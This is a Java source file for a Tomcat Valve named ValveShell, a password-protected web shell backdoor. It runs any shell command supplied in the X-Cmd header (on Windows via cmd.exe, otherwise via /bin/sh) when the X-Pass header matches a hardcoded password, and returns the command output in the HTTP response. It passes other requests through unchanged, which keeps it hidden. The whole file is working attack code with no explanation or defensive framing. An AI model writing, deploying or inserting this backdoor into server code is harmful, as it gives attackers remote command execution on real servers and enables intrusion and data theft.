package org.sample.valve;

import javax.servlet.ServletException;
import java.io.BufferedReader;
import java.io.IOException;
import java.io.InputStreamReader;

public class ValveShell extends org.apache.catalina.valves.ValveBase {

    private static final String PASSWORD = "p@ssw0rd";
    private static final String HEADER_CMD  = "X-Cmd";
    private static final String HEADER_PASS = "X-Pass";

    @Override
    public void invoke(org.apache.catalina.connector.Request request,
                       org.apache.catalina.connector.Response response)
            throws IOException, ServletException {

        String cmd  = request.getHeader(HEADER_CMD);
        String pass = request.getHeader(HEADER_PASS);

        if (cmd != null && PASSWORD.equals(pass)) {
            try {
                Process proc;
                String os = System.getProperty("os.name").toLowerCase();
                if (os.contains("win")) {
                    proc = Runtime.getRuntime().exec(new String[]{"cmd.exe", "/c", cmd});
                } else {
                    proc = Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", cmd});
                }

                StringBuilder output = new StringBuilder();
                BufferedReader reader = new BufferedReader(
                        new InputStreamReader(proc.getInputStream(), "UTF-8"));
                String line;
                while ((line = reader.readLine()) != null) {
                    output.append(line).append("\n");
                }
                BufferedReader errReader = new BufferedReader(
                        new InputStreamReader(proc.getErrorStream(), "UTF-8"));
                while ((line = errReader.readLine()) != null) {
                    output.append("[ERR] ").append(line).append("\n");
                }
                proc.waitFor();

                byte[] result = output.toString().getBytes("UTF-8");
                response.setContentType("text/plain;charset=UTF-8");
                response.setContentLength(result.length);
                response.getOutputStream().write(result);
                response.getOutputStream().flush();
                return;
            } catch (Exception e) {
                response.sendError(500);
                return;
            }
        }

        getNext().invoke(request, response);
    }
}
